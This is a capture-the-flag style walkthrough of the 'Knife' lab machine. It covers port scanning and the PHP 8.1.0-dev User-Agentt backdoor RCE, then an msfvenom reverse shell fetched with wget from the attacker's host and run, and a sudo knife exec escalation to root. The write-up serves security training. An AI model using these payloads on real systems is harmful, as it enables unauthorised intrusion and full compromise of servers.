### 1. Reconnaissance

#### 1.1 Port scanning

As a first step, we run a port scan with Nmap to identify which ports are open on the target machine. This lets us know which services are available and gives us an initial idea of where to continue.

```
nmap -p- --open -Pn -n -sS --min-rate 5000 $target
```

**Result:**

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

As we can see, we find two open ports: port **22**, corresponding to the SSH service, and port **80**, used by the HTTP service.

Now that we know the available ports, we run a second scan to gather more information about the services that are running. For this we use some Nmap options that identify versions and collect additional information.

```
nmap -p- --open -Pn -n -sS --min-rate 5000 -sVC $target -oN scan
```

**Result:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 be:54:9c:a3:67:c3:15:c3:64:71:7f:6a:53:4a:4c:21 (RSA)
|   256 bf:8a:3f:d4:06:e9:2e:87:4e:c9:7e:ab:22:0e:c0:ee (ECDSA)
|_  256 1a:de:a1:cc:37:ce:53:bb:1b:fb:2b:0b:ad:b3:f6:84 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Emergent Medical Idea
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

With this second scan we manage to identify the service versions. We also note that the machine runs Ubuntu and that the web server is powered by Apache.

For now we don't find any additional information that lets us move forward, so we'll keep investigating the web service.

#### 1.2 HTTP enumeration

Since port 80 is open, we'll focus on the web service. To get a first idea of the technologies it uses, we run WhatWeb:

```
whatweb http://$target
```

**Result:**

```
http://10.129.115.20 [200 OK] Apache[2.4.41], Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][Apache/2.4.41 (Ubuntu)], IP[10.129.115.20], PHP[8.1.0-dev], Script, Title[Emergent Medical Idea], X-Powered-By[PHP/8.1.0-dev]
```

Among the information obtained, what stands out is that the application uses **PHP 8.1.0-dev** as its server-side language.

This detail is important because it gives us a lead to keep investigating and to look for a known vulnerability related to that version.

### 2. Exploitation

While researching the PHP version identified earlier, we find information about a vulnerability affecting certain PHP 8.1.0-dev builds.

This version ships with a backdoor that can allow remote code execution (RCE).

To better understand how it works, we use the following article as a reference:

[PHP 8.1.0-dev Backdoor RCE](https://flast101.github.io/php-8.1.0-dev-backdoor-rce/)

With this finding we have a possible path to continue the exercise and check whether the machine is vulnerable.

#### 2.1 Confirming the vulnerability

To check whether the vulnerability we found is really present, we open Burp Suite and capture the request generated when accessing the application's main page.

<img src="/budahacksecurity/uploads/md_images/knife/knife1.png" style="max-width:100%; border-radius:8px;">

Looking at the request, we can see information about the PHP version the server is using. This lets us continue investigating the vulnerability identified earlier.

During the review we find that the vulnerability is related to a specific modification of the HTTP request's `User-Agent` header.

```
User-Agentt: zerodiumsystem("whoami && id");
```

<img src="/budahacksecurity/uploads/md_images/knife/knife2.png" style="max-width:100%; border-radius:8px;">

When running the test, we observe that the application responds to the request and returns information related to the commands sent. This confirms that remote code execution (RCE) exists.

#### 2.2 Gaining remote access

Once the vulnerability is confirmed, we continue the exercise to assess the scope of the access it can provide within the system.

**1. Preparing the environment**

For this stage we use Metasploit, a tool that lets us work with different security modules and manage the sessions obtained during a test.

```
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=LHOST LPORT=LPORT -f elf -o reverse.elf
```

We also prepare our local environment to receive and verify the connections generated during the lab.

```
[msf](Jobs:0 Agents:0) exploit(multi/handler) >> run
[*] Started reverse TCP handler on 10.10.15.227:4444
```

In the console we can see that the listener is started and waiting for a connection.

**2. Transfer and execution**

With the environment ready, we continue with the transfer stage for the file generated during the exercise.

To do this, we start a local HTTP server using PHP:

```
php -S 0.0.0.0:443
```

<img src="/budahacksecurity/uploads/md_images/knife/knife4.png" style="max-width:100%; border-radius:8px;">

```
User-Agentt: zerodiumsystem("wget http://10.10.15.227:443/reverse.elf -O /tmp/reverse.elf && chmod +x /tmp/reverse.elf && /tmp/reverse.elf");
```

Here we can see the file being transferred to the target machine.

Once the test is done, we check our console to see whether a connection was received.

<img src="/budahacksecurity/uploads/md_images/knife/knife5.png" style="max-width:100%; border-radius:8px;">

Finally, we observe that a remote session was established successfully and we manage to move on to the next stage of the exercise: post-exploitation.

### 3. Post-Exploitation

#### 3.1 Privilege escalation

Now that we have access to the system as the user `james`, our next goal is to escalate privileges to gain access as `root`.

To begin, we review the user's permissions with the following command:

```
sudo -l
```

We get the following result:

```
Matching Defaults entries for james on knife:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User james may run the following commands on knife:
    (root) NOPASSWD: /usr/bin/knife
```

As we can see, the user `james` is allowed to run the `/usr/bin/knife` binary as `root` without needing to provide a password.

This is interesting because `knife` is a Chef tool that, among its features, lets you run Ruby code directly from the terminal via the `exec` option and the `-E` parameter.

Taking advantage of the fact that we can run this tool with administrator privileges, we use that feature to obtain a session with `root` permissions:

```
james@knife:/$ sudo knife exec -E 'exec "/bin/bash"'
```

Once the command is executed, we get a terminal as `root`.

To verify that the escalation succeeded, we run:

```
root@knife:/# id
uid=0(root) gid=0(root) groups=0(root)
```

**What exactly happened?**

`knife exec` lets you run Ruby code. Inside that code we use `exec`, a Ruby function that replaces the current process with another program. In this case, we run `/bin/bash`.

Since `knife` was started via `sudo` with `root` permissions, the new Bash process also keeps those privileges.

This way, we escalate privileges from the user `james` to `root`, completing the Knife machine.
